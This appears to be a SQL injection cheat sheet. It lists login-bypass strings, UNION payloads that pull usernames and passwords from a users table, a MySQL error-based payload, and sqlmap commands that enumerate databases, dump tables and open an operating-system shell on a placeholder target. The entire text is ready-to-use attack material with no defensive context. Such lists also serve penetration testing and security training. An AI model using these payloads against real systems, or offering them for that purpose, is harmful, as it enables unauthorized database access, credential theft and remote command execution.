
```
# Manual payloads (login bypass)
' OR '1'='1
' OR '1'='1' -- -
admin'--

# Union-based
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT username,password,NULL FROM users-- -

# Error-based (MySQL)
' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -

# sqlmap — automated
sqlmap -u "http://target/page.php?id=1" --dbs
sqlmap -u "http://target/page.php?id=1" -D dbname --tables
sqlmap -u "http://target/page.php?id=1" -D dbname -T users --dump
sqlmap -u "http://target/page.php?id=1" --cookie="PHPSESSID=xyz" --dbs
sqlmap -r request.txt --dbs                 # from Burp-captured request file
sqlmap -u "http://target/page.php?id=1" --os-shell
```